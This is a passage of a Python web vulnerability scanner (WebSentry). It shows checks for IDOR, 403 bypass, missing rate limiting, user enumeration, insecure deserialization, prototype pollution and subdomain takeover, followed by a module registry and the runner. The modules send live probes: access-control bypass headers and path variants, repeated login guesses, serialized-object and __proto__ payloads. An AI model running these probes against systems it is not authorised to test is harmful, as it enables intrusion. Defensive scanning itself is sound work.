                         "Authorization code can be stolen via attacker redirect",
                         f"Location: {loc[:120]}", "oauth_misconfig", "A07")
                return
            if resp.status_code in (400, 401, 403) and \
               re.search(r"client_id|invalid_client|unknown client", resp.text, re.I):
                self.add("low", f"OAuth client_id enumeration at {path}",
                         "Error differentiates valid/invalid client_id",
                         resp.text[:120], "oauth_misconfig", "A07")
                return

    # ===================================================== 33. IDOR
    def m_idor(self):
        endpoint_bases = ["/api/users/", "/api/user/", "/api/orders/", "/orders/",
                          "/api/invoices/", "/invoices/", "/user/", "/profile/",
                          "/api/accounts/", "/accounts/"]
        consecutive = {}
        for base in endpoint_bases:
            hits = 0
            for rid in range(1, 5):
                resp = self.safe_get(self.base_url + base + str(rid),
                                     allow_redirects=False)
                if resp is None:
                    break
                if resp.status_code == 200 and len(resp.content) > 10:
                    if re.search(r'"id"|\bid\b|email|user|order|invoice', resp.text, re.I):
                        hits += 1
                else:
                    break
            if hits >= 2:
                consecutive[base] = hits
        if consecutive:
            base = list(consecutive)[0]
            self.add("medium", f"Sequential resource IDs accessible (IDOR indicator) {base}",
                     f"{consecutive[base]} sequential objects returned without auth - "
                     f"verify ownership enforcement",
                     f"GET {base}1..{consecutive[base]}", "idor", "A01")
            return
        # query-style IDOR (e.g. /profile?id=1..N unauthenticated)
        query_targets = self.param_targets(["id", "uid", "user_id", "account_id"])[:14]
        query_targets = [(u, p) for (u, p) in query_targets
                         if urllib.parse.urlparse(u).query][:4]
        for probe_url, param in query_targets:
            hits = 0
            for rid in range(1, 5):
                resp = self.safe_get(self.with_param(probe_url, param, str(rid)),
                                     allow_redirects=False)
                if resp is None or resp.status_code != 200:
                    break
                if len(resp.content) > 10 and \
                   re.search(r"email|ssn|username|profile|role|invoice|order|phone",
                             resp.text, re.I):
                    hits += 1
            if hits >= 3:
                self.add("medium",
                         f"Sequential IDs accessible without auth (IDOR) "
                         f"{self.short(probe_url)}",
                         f"{hits} sequential object IDs returned user data with no "
                         f"authentication - verify ownership checks",
                         f"GET {self.with_param(probe_url, param, '1')} .. 4",
                         "idor", "A01")
                return

    # ===================================================== 34. Auth bypass (403 evasion)
    def m_auth_bypass(self):
        candidates = ["/admin", "/internal", "/internal-only", "/api/admin",
                      "/manage", "/panel", "/dashboard", "/debug"]
        for path in candidates:
            base = self.safe_get(self.base_url + path, allow_redirects=False)
            if base is None or base.status_code not in (401, 403):
                continue
            variants = [
                ({"X-Forwarded-For": "127.0.0.1"}, path),
                ({"X-Custom-IP-Authorization": "127.0.0.1"}, path),
                ({"X-Original-URL": "/"}, path),
                ({"X-Rewrite-URL": "/"}, path),
                ({"Cookie": "is_admin=1; admin=1; role=admin"}, path),
                ({"Cookie": "isAdmin=true"}, path),
                ({}, path + "/"),
                ({}, path + "/%2e"),
                ({}, path + "/..;/"),
                ({}, path.replace("/", "/./", 1)),
            ]
            for headers, vpath in variants:
                resp = self.safe_get(self.base_url + vpath, allow_redirects=False,
                                     headers=headers)
                if resp is not None and resp.status_code == 200 and len(resp.content) > 10:
                    self.add("high", f"403/401 bypass on {path}",
                             f"Access control bypassed with headers/path variant "
                             f"({vpath or headers})", f"status {base.status_code} -> 200",
                             "auth_bypass", "A01")
                    return

    # ===================================================== 35. Rate limiting
    def m_rate_limit(self):
        candidates = ["/login", "/signin", "/auth", "/api/login", "/forgot-password",
                      "/reset"]
        for path in candidates:
            url = self.base_url + path
            meta = self.form_meta().get(url)
            fields = [f for f in (meta or {}).get("fields", [])
                      if "pass" in f.lower() or "pwd" in f.lower()]
            if fields:
                pf = fields[0]
                uf = next((f for f in meta["fields"] if f != pf), "user")
            else:
                uf, pf = "user", "pass"
            resp = self.safe_post(url, data={uf: "websentry", pf: "websentry"})
            if resp is None or resp.status_code >= 500:
                continue
            codes = []
            for _ in range(8):
                r = self.safe_post(url, data={uf: f"ws{random.randint(1, 9999)}",
                                              pf: "wrongpass"})
                if r is None:
                    break
                codes.append(r.status_code)
                blob = r.text.lower()
                if r.status_code == 429 or "too many" in blob or "captcha" in blob or \
                   "locked" in blob or "throttl" in blob:
                    return
            if codes and all(c in (200, 302) for c in codes):
                self.add("low", f"No rate limiting on POST {path}",
                         "8 rapid guesses accepted without lockout (HTTP 200/302) - "
                         "brute-force possible",
                         "8/8 requests HTTP 200/302", "rate_limit", "A07")
            return

    # ===================================================== 36. Email enumeration
    def m_email_enumeration(self):
        r = self.get_home()
        if r is None:
            return
        emails = re.findall(r"[\w.+-]+@[\w-]+\.[\w.-]{2,}", r.text)
        known = emails[0] if emails else None
        unknown = f"ws-canary-{CANARY}@example.invalid"
        paths = ["/forgot-password", "/password/reset", "/api/password/reset",
                 "/reset-password", "/password/email"]
        for path in paths:
            url = self.base_url + path
            r_known = self.safe_post(url, data={"email": known}) if known else None
            r_unknown = self.safe_post(url, data={"email": unknown})
            if r_unknown is None:
                continue
            if r_known is None:
                continue
            uk = r_known.text.lower()
            uu = r_unknown.text.lower()
            sent_sig = re.search(r"sent|reset link|mail has|check your", uk)
            miss_sig = re.search(r"no account|not found|does not exist|doesn't exist|invalid", uu)
            if sent_sig and miss_sig:
                self.add("medium", f"User enumeration via {path}",
                         "Known email gets 'sent' message, unknown gets 'not found'",
                         f"known: {sent_sig.group(0)} / unknown: {miss_sig.group(0)}",
                         "email_enumeration", "A07")
                return

    # ===================================================== 37. Session security
    def m_session_security(self):
        r = self.get_home()
        if r is None:
            return
        for cookie in self.session.cookies:
            name = (cookie.name or "").lower()
            if any(t in name for t in ("session", "sid", "sess", "auth", "token")):
                value = cookie.value or ""
                if len(value) < 16 and len(value) > 0:
                    self.add("low", f"Short/predictable session token '{cookie.name}'",
                             f"Token only {len(value)} chars - brute-forceable",
                             f"{cookie.name}={value}", "session_security", "A07")

    # ===================================================== 38. Sensitive files
    def m_sensitive_files(self):
        for path, sev, why in SENSITIVE_PATHS:
            resp = self.safe_get(f"{self.base_url}/{path}", allow_redirects=False)
            if resp is None:
                continue
            if resp.status_code == 200 and len(resp.content) > 0:
                if path == "robots.txt" and "disallow" not in resp.text.lower():
                    continue
                if path == "package.json" and "dependencies" not in resp.text.lower():
                    continue
                self.add(sev, f"Exposed: /{path}", why,
                         f"HTTP 200, {len(resp.content)} bytes", "sensitive_files", "A05")

    # ===================================================== 39. Admin panels
    def m_exposed_admin(self):
        for path in ADMIN_PATHS:
            resp = self.safe_get(f"{self.base_url}/{path}", allow_redirects=False)
            if resp is None:
                continue
            if resp.status_code == 200 and len(resp.content) > 50:
                sev = "high" if "phpmyadmin" in path or "manager/html" in path else "medium"
                self.add(sev, f"Admin panel exposed: /{path}",
                         "Login brute-force surface / sensitive functionality",
                         f"HTTP 200, {len(resp.content)} bytes", "exposed_admin", "A05")

    # ===================================================== 40. Directory listing
    def m_directory_listing(self):
        for d in DIRS_LISTING:
            resp = self.safe_get(f"{self.base_url}/{d}", allow_redirects=False)
            if resp is None:
                continue
            body = resp.text.lower()
            if "directory listing for" in body or \
               ("index of /" in body and "<a href" in body) or \
               ("uploaded files" in body and "<a href" in body):
                self.add("medium", f"Directory listing enabled: /{d}",
                         "Attacker can browse and download all files",
                         d, "directory_listing", "A05")

    # ===================================================== 41. GraphQL
    def m_graphql_introspection(self):
        for path in GRAPHQL_PATHS:
            url = self.base_url + path
            resp = self.safe_post(url, js=GRAPHQL_INTROSPECTION,
                                  headers={"Content-Type": "application/json"})
            if resp is not None and "__schema" in resp.text:
                self.add("high", f"GraphQL introspection enabled at {path}",
                         "Full schema readable - map queries/mutations for attack",
                         resp.text[:150], "graphql_introspection", "A05")
                return
            resp = self.safe_get(url + "?query=" +
                                 urllib.parse.quote(GRAPHQL_INTROSPECTION["query"]))
            if resp is not None and "__schema" in resp.text:
                self.add("high", f"GraphQL introspection enabled (GET) at {path}",
                         "Full schema readable via GET query param",
                         resp.text[:150], "graphql_introspection", "A05")
                return

    # ===================================================== 42. API docs
    def m_api_docs(self):
        for path, sev, why in API_DOC_PATHS:
            resp = self.safe_get(f"{self.base_url}/{path}", allow_redirects=False)
            if resp is None or resp.status_code != 200 or len(resp.content) == 0:
                continue
            body = resp.text[:2000].lower()
            if path.endswith(".json") and not ("openapi" in body or "swagger" in body):
                continue
            if "swagger" not in body and "openapi" not in body and \
               "api-docs" not in body and "redoc" not in body and path not in ("graphiql",):
                continue
            self.add(sev, f"API documentation exposed: /{path}", why,
                     f"HTTP 200, {len(resp.content)} bytes", "api_docs", "A05")

    # ===================================================== 43. File upload
    def m_file_upload(self):
        pages = ["/", "/upload", "/profile", "/settings", "/media", "/admin"]
        for path in pages:
            r = self.safe_get(self.base_url + path)
            if r is None:
                continue
            if re.search(r'type=["\']?file["\']?', r.text, re.I) or \
               "multipart/form-data" in r.text:
                action = re.search(r"<form[^>]*action=['\"]?([^'\" >]+)", r.text, re.I)
                self.add("info", f"File upload endpoint found at {path}",
                         "Test for unrestricted upload, extension bypass, path traversal, "
                         "XXE in docx/svg, EICAR etc.",
                         f"action={action.group(1) if action else '?'}",
                         "file_upload", "A05")
                return

    # ===================================================== 44. XML-RPC
    def m_xmlrpc(self):
        resp = self.safe_get(self.base_url + "/xmlrpc.php", allow_redirects=False)
        if resp is not None and resp.status_code == 200 and \
           "xml-rpc" in resp.text.lower():
            self.add("low", "XML-RPC endpoint enabled (/xmlrpc.php)",
                     "Enables brute-force (system.multicall) and pingback abuse",
                     resp.text[:100], "xmlrpc", "A05")

    # ===================================================== 45. CMS fingerprint
    def m_cms_fingerprint(self):
        r = self.get_home()
        if r is None:
            return
        cms = None
        for pattern, name, extras in CMS_MARKERS:
            if re.search(pattern, r.text, re.I):
                cms = (name, extras)
                break
        if not cms:
            return
        name, extras = cms
        self.add("info", f"CMS detected: {name}",
                 "Probe CMS-specific paths for known issues", name,
                 "cms_fingerprint", "A06")
        if name == "WordPress":
            resp = self.safe_get(self.base_url + "/wp-json/wp/v2/users")
            if resp is not None and resp.status_code == 200 and '"slug"' in resp.text:
                self.add("medium", "WordPress user enumeration via REST API",
                         "Valid usernames leaked by /wp-json/wp/v2/users",
                         resp.text[:120], "cms_fingerprint", "A07")
            resp = self.safe_get(self.base_url + "/readme.html", allow_redirects=False)
            if resp is not None and resp.status_code == 200 and \
               "wordpress" in resp.text.lower():
                self.add("info", "WordPress readme.html exposed",
                         "Version disclosure via readme", "", "cms_fingerprint", "A06")

    # ===================================================== 46. Deserialization
    def m_deserialization(self):
        php_payload = 'O:8:"stdClass":0:{}'
        java_payload = "rO0ABXNyABE=" + CANARY
        paths = ["/api/import", "/import", "/deserialize", "/api/data", "/session"]
        for path in paths:
            url = self.base_url + path
            resp = self.safe_post(url, data={"data": php_payload})
            if resp is not None and re.search(r"stdClass|unserializ", resp.text, re.I):
                self.add("medium", f"Insecure deserialization surface at {path}",
                         "Server processed PHP serialized object - RCE via gadget "
                         "chains possible (phpggc)",
                         resp.text[:120], "deserialization", "A08")
                return
            resp = self.safe_post(url, data={"data": java_payload})
            if resp is not None and re.search(r"streamcorrupted|invalidclass|"
                                              r"readobject|java\.io", resp.text, re.I):
                self.add("medium", f"Java deserialization surface at {path}",
                         "Server accepted Java serialized data - ysoserial gadget "
                         "chains possible", resp.text[:120], "deserialization", "A08")
                return
            # Python pickle probe - invalid module triggers a distinctive error
            pickled = base64.b64encode(
                b"cwebsentry_fake_module\nattribute\n.").decode()
            for field in ("data", "object", "payload", "state"):
                resp = self.safe_post(url, data={field: pickled})
                if resp is not None and re.search(
                        r"restore failed|no module named|unpickling|"
                        r"pickle", resp.text, re.I):
                    self.add("medium",
                             f"Insecure Python deserialization surface at {path}",
                             "Server restored a serialized Python object (pickle) - "
                             "RCE via crafted opcodes/gadget payloads",
                             resp.text[:120], "deserialization", "A08")
                    return

    # ===================================================== 47. Prototype pollution
    def m_prototype_pollution(self):
        canary = f"WEBS-PP-{CANARY}"
        query_payloads = [
            f"__proto__[{canary}]=1",
            f"constructor[prototype][{canary}]=1",
            f"__proto__={canary}",
        ]
        candidates = ["/pollute", "/config", "/settings", "/search", "/"]
        for path in candidates:
            for qp in query_payloads:
                resp = self.safe_get(self.base_url + path + "?" + urllib.parse.quote(qp, safe="[]="))
                if resp is None:
                    continue
                if canary in resp.text:
                    self.add("medium", f"Server-side prototype pollution at {path}",
                             "Canary merged into server object via __proto__/constructor "
                             "query - RCE/device fingerprint possible",
                             f"?{qp}", "prototype_pollution", "A03")
                    return
        # client-side
        r = self.get_home()
        if r is not None and re.search(r"(merge|deepmerge|defaultsDeep|Object\.assign)"
                                       r"[^;\n]{0,60}__proto__", r.text, re.I):
            self.add("low", "Client-side merge sink with __proto__ (PP candidate)",
                     "Check DOM for pollutable merge functions", "",
                     "prototype_pollution", "A03")

    # ===================================================== 48. postMessage
    def m_postmessage(self):
        sources = []
        r = self.get_home()
        if r is not None:
            sources.append(("/", r.text))
            for src in re.findall(r'<script[^>]+src=["\']([^"\']+)', r.text, re.I)[:5]:
                url = urllib.parse.urljoin(self.base_url + "/", src)
                resp = self.safe_get(url)
                if resp is not None:
                    sources.append((self.short(url), resp.text))
        for where, text in sources:
            m = re.search(r"postMessage\s*\([^;]{0,200}?['\"]\*['\"]", text, re.I)
            if m:
                self.add("medium", f"postMessage wildcard target in {where}",
                         "window.postMessage with '*' accepts/receives from any origin",
                         m.group(0)[:120], "postmessage", "A05")
            if re.search(r"addEventListener\(['\"]message['\"]", text, re.I):
                self.add("info", f"message listener present in {where}",
                         "Verify origin validation inside the handler", "",
                         "postmessage", "A05")

    # ===================================================== 49. Secrets in JS
    def m_secrets_in_js(self):
        sources = []
        r = self.get_home()
        if r is not None:
            sources.append(("/", r.text))
            for src in re.findall(r'<script[^>]+src=["\']([^"\']+)', r.text, re.I)[:8]:
                url = urllib.parse.urljoin(self.base_url + "/", src)
                resp = self.safe_get(url)
                if resp is not None:
                    sources.append((self.short(url), resp.text))
        for pattern, sev, label in JS_SECRET_PATTERNS:
            for where, text in sources:
                m = re.search(pattern, text)
                if m:
                    self.add(sev, f"{label} ({where})",
                             "Hardcoded secret found in client-side code - rotate & "
                             "move to backend", m.group(0)[:60], "secrets_in_js", "A02")
                    break

    # ===================================================== 50. Source maps
    def m_source_maps(self):
        r = self.get_home()
        if r is None:
            return
        for src in re.findall(r'<script[^>]+src=["\']([^"\']+)', r.text, re.I)[:6]:
            url = urllib.parse.urljoin(self.base_url + "/", src)
            resp = self.safe_get(url)
            if resp is None:
                continue
            m = re.search(r"sourceMappingURL=([^\s'\"]+)", resp.text)
            if not m:
                continue
            map_url = urllib.parse.urljoin(url, m.group(1))
            mresp = self.safe_get(map_url)
            if mresp is not None and mresp.status_code == 200 and \
               mresp.text.strip().startswith("{"):
                self.add("low", f"Source map exposed: {self.short(map_url)}",
                         "Original source code recoverable from .map file",
                         m.group(1), "source_maps", "A05")

    # ===================================================== 51. Mixed content
    def m_mixed_content(self):
        if self.scheme != "https":
            return
        r = self.get_home()
        if r is None:
            return
        mixed = re.findall(r'(?:src|href)=["\']http://[^"\']+', r.text)[:5]
        if mixed:
            self.add("low", "Mixed content on HTTPS page",
                     "Insecure http:// resources can be MITM'd",
                     "; ".join(mixed)[:200], "mixed_content", "A02")

    # ===================================================== 52. Email disclosure
    def m_email_disclosure(self):
        r = self.get_home()
        if r is None:
            return
        emails = list(dict.fromkeys(re.findall(r"[\w.+-]+@[\w-]+\.[\w.-]{2,}", r.text)))
        emails = [e for e in emails if not e.endswith((".png", ".jpg", ".gif"))]
        if emails:
            self.add("low", "Email addresses disclosed in page source",
                     "Useful for phishing/user enumeration",
                     ", ".join(emails[:5]), "email_disclosure", "A09")

    # ===================================================== 53. Internal IP disclosure
    def m_internal_ip(self):
        ip_re = re.compile(r"\b(10\.\d{1,3}\.\d{1,3}\.\d{1,3}|"
                           r"172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|"
                           r"192\.168\.\d{1,3}\.\d{1,3}|"
                           r"169\.254\.\d{1,3}\.\d{1,3})\b")
        pages = ["/", "/debug", "/status", "/health", "/actuator", "/server-status"]
        for link in list(self.discover_links())[:6]:
            pages.append(urllib.parse.urlparse(link).path)
        for path in dict.fromkeys(pages):
            r = self.safe_get(self.base_url + path)
            if r is None:
                continue
            m = ip_re.search(r.text)
            if m and not re.match(r"^/$", path):
                self.add("medium", f"Internal IP disclosed at {path}",
                         "Private/internal address leaked in response - "
                         "aids SSRF/pivot", m.group(1), "internal_ip", "A05")
                return
            if m:
                self.add("low", f"Internal IP disclosed at {path}",
                         "Private/internal address leaked in response",
                         m.group(1), "internal_ip", "A05")
                return

    # ===================================================== 54. HTTP methods
    def m_http_methods(self):
        try:
            self._pace()
            with self._lock:
                self.requests_made += 1
            r = self.session.options(self.base_url, timeout=self.timeout,
                                     allow_redirects=False)
            allow = r.headers.get("Allow", "") or r.headers.get("Public", "")
        except requests.RequestException:
            allow = ""
        dangerous = [m for m in ("PUT", "DELETE", "TRACE", "PATCH", "CONNECT", "MOVE")
                     if m in allow.upper()]
        if dangerous:
            self.add("medium", f"Dangerous HTTP methods allowed: {', '.join(dangerous)}",
                     "PUT/DELETE allow file manipulation, TRACE enables XST",
                     f"Allow: {allow}", "http_methods", "A05")
        buf = self.raw_request(self.host, self.port,
                               f"TRACE /websentry-probe HTTP/1.1\r\n"
                               f"Host: {self.host}\r\n\r\n".encode(), timeout=4)
        if buf and b"websentry-probe" in buf:
            self.add("medium", "TRACE method enabled (Cross-Site Tracing)",
                     "Request reflected by TRACE - HttpOnly cookie bypass on old browsers",
                     buf[:120].decode(errors="replace"), "http_methods", "A05")

    # ===================================================== 55. Verbose errors
    def m_verbose_errors(self):
        sigs = [
            (r"Traceback \(most recent call last\)", "high", "Python stack trace"),
            (r"ZeroDivisionError|NameError|TypeError:|KeyError:", "high", "Python exception detail"),
            (r"Fatal error|PHP Warning|PHP Notice|Deprecated:", "medium", "PHP error detail"),
            (r"at (org|java|com)\.[\w.]+\(", "medium", "Java stack trace"),
            (r"System\.Web\.HttpUnhandledException|ASP\.NET is configured", "medium", ".NET error page"),
            (r"stack trace|stacktrace", "low", "Stack trace section present"),
            (r"Warning: [^\n]{10,}", "low", "Server warning surfaced"),
        ]
        candidates = ["/error?x=1&y=0", "/divide?x=1&y=0", "/calc?x=1&y=0",
                      "/?debug=true", "/?admin=true", "/?test=1", "/?errors=1",
                      "/divide/1/0"]
        for link in list(self.discover_links())[:10]:
            parsed = urllib.parse.urlparse(link)
            if parsed.path not in ("", "/"):
                candidates.append(parsed.path + (("?" + parsed.query) if parsed.query else ""))
        for path in dict.fromkeys(candidates):
            resp = self.safe_get(self.base_url + path, allow_redirects=False)
            if resp is None or (resp.status_code < 400 and "traceback" not in resp.text.lower()):
                continue
            for pattern, sev, label in sigs:
                m = re.search(pattern, resp.text, re.I)
                if m:
                    self.add(sev, f"Verbose error page at {path}",
                             f"{label} exposed - internal paths/libraries visible",
                             m.group(0)[:100], "verbose_errors", "A09")
                    return

    # ===================================================== 56. WebSocket endpoints
    def m_websocket(self):
        r = self.get_home()
        if r is None:
            return
        blob = r.text
        for src in re.findall(r'<script[^>]+src=["\']([^"\']+)', r.text, re.I)[:5]:
            url = urllib.parse.urljoin(self.base_url + "/", src)
            resp = self.safe_get(url)
            if resp is not None:
                blob += resp.text
        found = re.findall(r"(?:ws|wss)://[^\s'\"<>]+", blob)
        if found:
            self.add("low", "WebSocket endpoints referenced",
                     "Audit auth/origin checks on WS handshake",
                     ", ".join(list(dict.fromkeys(found))[:4]), "websocket", "A05")

    # ===================================================== 57. Subdomain takeover
    def m_subdomain_takeover(self):
        if re.match(r"^\d+\.\d+\.\d+\.\d+$", self.host) or \
           self.host in ("localhost", ""):
            return
        for sub in ("www", "mail", "dev", "blog", "api", "staging", "admin",
                    "test", "app", "old"):
            fqdn = f"{sub}.{self.host}"
            try:
                socket.gethostbyname(fqdn)
            except OSError:
                continue  # unresolvable = not takeover-able here
            url = f"{self.scheme}://{fqdn}/"
            try:
                self._pace()
                with self._lock:
                    self.requests_made += 1
                resp = requests.get(url, timeout=5, verify=False, allow_redirects=True)
            except requests.RequestException:
                continue
            for pattern, service, sev in SUB_TAKEOVER_FINGERPRINTS:
                if re.search(pattern, resp.text, re.I):
                    self.add(sev, f"Subdomain takeover candidate: {fqdn} ({service})",
                             "Dangling DNS to " + service + " - claim the service "
                             "to take over the subdomain", pattern,
                             "subdomain_takeover", "A05")
                    return

    # ===================================================== 58. S3 buckets
    def m_s3_buckets(self):
        r = self.get_home()
        if r is None:
            return
        blob = r.text
        for src in re.findall(r'<script[^>]+src=["\']([^"\']+)', r.text, re.I)[:5]:
            url = urllib.parse.urljoin(self.base_url + "/", src)
            resp = self.safe_get(url)
            if resp is not None:
                blob += resp.text
        buckets = re.findall(r"https?://([a-zA-Z0-9._-]+\.[a-zA-Z0-9._-]*s3[.-]"
                             r"[a-zA-Z0-9.-]*amazonaws\.com)", blob)
        if buckets:
            self.add("info", "S3 bucket URLs disclosed",
                     "Check for public listing/writable buckets",
                     ", ".join(dict.fromkeys(buckets)), "s3_buckets", "A05")

    # ===================================================== 59. robots.txt secrets
    def m_robots_secrets(self):
        resp = self.safe_get(f"{self.base_url}/robots.txt", allow_redirects=False)
        if resp is None or resp.status_code != 200:
            return
        paths = []
        for line in resp.text.splitlines():
            m = re.match(r"^\s*(?:Disallow|Allow|disallow|allow)\s*:\s*(/\S*)", line)
            if m and m.group(1) not in ("/", "*"):
                paths.append(m.group(1))
        paths = list(dict.fromkeys(paths))[:15]
        if paths:
            self.add("info", "robots.txt lists hidden paths",
                     "Disallow entries reveal internal structure - review manually",
                     " | ".join(paths[:8]), "robots_secrets", "A05")
        for path in paths:
            low_path = path.lower()
            if low_path.startswith("/admin") or "forgot" in low_path:
                continue  # covered by dedicated modules
            ext = low_path.rsplit(".", 1)[-1] if "." in low_path else ""
            if ext in ("zip", "sql", "bak", "tar", "gz", "7z", "rar", "env"):
                continue  # covered by sensitive_files module
            probe = self.safe_get(self.base_url + path, allow_redirects=False)
            if probe is None or probe.status_code != 200 or len(probe.content) == 0:
                continue
            self.add("info", f"robots.txt reveals accessible path: {path}",
                     "Hidden path listed in robots.txt is reachable",
                     f"HTTP 200, {len(probe.content)} bytes", "robots_secrets", "A05")

    # ===================================================== 60. TLS/SSL
    def m_tls_ssl(self):
        if self.scheme != "https":
            self.add("medium", "No HTTPS (plain HTTP)",
                     "Traffic can be sniffed/MITM'd", "", "tls_ssl", "A02")
            return
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with socket.create_connection((self.host, self.port), timeout=6) as sock:
                with ctx.wrap_socket(sock, server_hostname=self.host) as s:
                    cipher = s.cipher()
                    version = s.version() or ""
                    if version and version not in ("TLSv1.2", "TLSv1.3"):
                        self.add("medium", f"Weak TLS protocol: {version}",
                                 "Modern clients reject old TLS versions",
                                 version, "tls_ssl", "A02")
                    if cipher and ("RC4" in cipher[0] or "3DES" in cipher[0]):
                        self.add("medium", f"Weak TLS cipher: {cipher[0]}",
                                 "Cipher is deprecated", cipher[0], "tls_ssl", "A02")
        except Exception as e:
            self.add("low", "TLS handshake issue", str(e)[:100], "", "tls_ssl", "A02")


# =========================================================================
# Module registry: (name, owasp, level, description)
# =========================================================================
MODULES = [
    ("weak_credentials",      "A07", "active",  "Default/weak credentials on login forms"),
    ("security_headers",      "A05", "passive", "Security response header audit"),
    ("cookie_flags",          "A05", "passive", "Cookie Secure/HttpOnly/SameSite flags"),
    ("server_disclosure",     "A05", "passive", "Server/X-Powered-By version leak"),
    ("tech_stack",            "A06", "passive", "CMS/framework/generator fingerprint"),
    ("waf_fingerprint",       "A05", "passive", "WAF/proxy detection (CDN evasion intel)"),
    ("reflected_xss",         "A03", "active",  "Reflected XSS via payload library"),
    ("dom_xss",               "A03", "passive", "DOM XSS sinks reading browser sources"),
    ("html_injection",        "A03", "active",  "Arbitrary HTML/markup injection"),
    ("sqli_error",            "A03", "active",  "Error-based SQL injection"),
    ("sqli_boolean",          "A03", "active",  "Boolean-based blind SQL injection"),
    ("sqli_time",             "A03", "active",  "Time-based blind SQL injection"),
    ("nosql_injection",       "A03", "active",  "MongoDB operator ($ne/$gt/$regex) injection"),
    ("ldap_injection",        "A03", "active",  "LDAP filter injection"),
    ("xpath_injection",       "A03", "active",  "XPath injection"),
    ("command_injection",     "A03", "active",  "OS command injection (echo + time-based)"),
    ("ssti",                  "A03", "active",  "Server-side template injection (Jinja/Twig/Freemarker/ERB)"),
    ("xxe",                   "A03", "active",  "XML external entity injection (in-band + error)"),
    ("path_traversal",        "A01", "active",  "Path traversal / LFI (/etc/passwd, win.ini)"),
    ("lfi_wrappers",          "A03", "active",  "PHP wrapper LFI (php://filter)"),
    ("rfi",                   "A03", "active",  "Remote file inclusion (canary)"),
    ("ssrf",                  "A10", "active",  "SSRF incl. AWS/Azure/GCP metadata"),
    ("open_redirect",         "A01", "active",  "Open redirect (302 + client-side)"),
    ("crlf_injection",        "A05", "active",  "CRLF / HTTP response splitting"),
    ("host_header_injection", "A05", "active",  "Host/X-Forwarded-Host header attacks"),
    ("cache_poisoning",       "A05", "active",  "Web cache poisoning (X-Forwarded-Host)"),
    ("request_smuggling",     "A05", "active",  "HTTP request smuggling (CL.TE)"),
    ("cors",                  "A05", "active",  "CORS misconfiguration (origin reflect/null/wildcard)"),
    ("clickjacking",          "A05", "passive", "Framing protection (XFO/frame-ancestors)"),
    ("csp_weakness",          "A05", "passive", "CSP unsafe-inline / wildcard analysis"),
    ("csrf",                  "A01", "passive", "POST forms without anti-CSRF token"),
    ("jwt_flaws",             "A07", "active",  "JWT alg=none, weak HMAC secret, missing exp"),
    ("oauth_misconfig",       "A07", "active",  "OAuth redirect_uri validation & client enumeration"),
    ("idor",                  "A01", "active",  "Sequential ID access without auth (IDOR)"),
    ("auth_bypass",           "A01", "active",  "403/401 bypass (X-Original-URL, XFF, ..;/ etc)"),
    ("rate_limit",            "A07", "active",  "Missing rate limiting on auth endpoints"),
    ("email_enumeration",     "A07", "active",  "Password-reset user enumeration"),
    ("session_security",      "A07", "passive", "Session token entropy/length"),
    ("sensitive_files",       "A05", "active",  ".git/.env/backups/keys/actuator exposure"),
    ("exposed_admin",         "A05", "active",  "Admin panels & phpMyAdmin exposure"),
    ("directory_listing",     "A05", "active",  "Directory listing enabled"),
    ("graphql_introspection", "A05", "active",  "GraphQL introspection/schema leak"),
    ("api_docs",              "A05", "active",  "Swagger/OpenAPI/Redoc exposure"),
    ("file_upload",           "A05", "passive", "File upload endpoint discovery"),
    ("xmlrpc",                "A05", "active",  "XML-RPC enabled (WP brute-force)"),
    ("cms_fingerprint",       "A06", "active",  "CMS-specific paths (wp-json users etc)"),
    ("deserialization",       "A08", "active",  "PHP/Java insecure deserialization surface"),
    ("prototype_pollution",   "A03", "active",  "__proto__/constructor query pollution"),
    ("postmessage",           "A05", "passive", "postMessage wildcard + listeners"),
    ("secrets_in_js",         "A02", "passive", "API keys/tokens in JS (AWS/GH/Slack/Stripe)"),
    ("source_maps",           "A05", "passive", "Exposed .map source maps"),
    ("mixed_content",         "A02", "passive", "http:// resources on HTTPS page"),
    ("email_disclosure",      "A09", "passive", "Emails disclosed in source"),
    ("internal_ip",           "A05", "passive", "Internal/private IP leak in responses"),
    ("http_methods",          "A05", "active",  "Dangerous methods (TRACE/PUT/DELETE)"),
    ("verbose_errors",        "A09", "active",  "Stack traces / debug error pages"),
    ("websocket",             "A05", "passive", "WebSocket endpoint disclosure"),
    ("subdomain_takeover",    "A05", "active",  "Subdomain takeover fingerprints"),
    ("s3_buckets",            "A05", "passive", "S3 bucket URLs disclosed"),
    ("robots_secrets",        "A05", "active",  "robots.txt hidden path discovery"),
    ("tls_ssl",               "A02", "active",  "TLS protocol/cipher strength"),
]


# =========================================================================
# Runner & report
# =========================================================================
def run(self, modules_filter=None, skip_filter=None):
    print("\n[*] Target reachability")
    r = self.get_home()
    if r is None:
        self.add("critical", "Target unreachable",
                 f"Could not connect to {self.base_url}", "", "reachability", "")
        self.report([])
        return
    self.add("info", "Target reachable",
             f"HTTP {r.status_code}, {len(r.content)} bytes", "", "reachability", "")
    log("ok", f"{self.base_url} -> HTTP {r.status_code}")

    selected = MODULES
    if modules_filter:
        selected = [m for m in selected
                    if any(t.strip() in m[0] for t in modules_filter)]
    if skip_filter:
        selected = [m for m in selected
                    if not any(t.strip() in m[0] for t in skip_filter)]

    if self.threads > 1:
        results = {}
        pre_run = [m for m in selected if m[0] == "weak_credentials"]
        parallel = [m for m in selected if m[0] != "weak_credentials"]
        for name, _owasp, _lvl, desc in pre_run:
            results[name] = self._run_one(name, desc)
        with ThreadPoolExecutor(max_workers=self.threads) as pool:
            futures = {pool.submit(self._run_one, name, desc): name
                       for name, _owasp, _lvl, desc in parallel}
            for fut in as_completed(futures):
                results[futures[fut]] = fut.result()
        for name, _owasp, _lvl, desc in selected:
            print(f"[done] {name} - {desc}")
    else:
        total = len(selected)
        for i, (name, owasp, level, desc) in enumerate(selected, 1):
            print(f"\n[*] [{i}/{total}] {c(name, '1;36')} ({owasp}, {level}) - {desc}")
            self._run_one(name, desc)

    self.report([m[0] for m in selected])


def _run_one(self, name, desc):
    t0 = time.time()
    try:
        getattr(self, f"m_{name}")()
    except Exception as e:  # never let one module kill the scan
        with self._lock:
            self.errors.append({"module": name, "error": f"{type(e).__name__}: {e}"})
        log("low", f"module error: {type(e).__name__}: {e}")
    return time.time() - t0


def report(self, modules_run):
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    self.findings.sort(key=lambda f: order.get(f.severity, 5))

    print("\n" + "=" * 62)
    print(" WEBSENTRY SCAN REPORT")
    print("=" * 62)
    print(f" Target      : {self.base_url}")
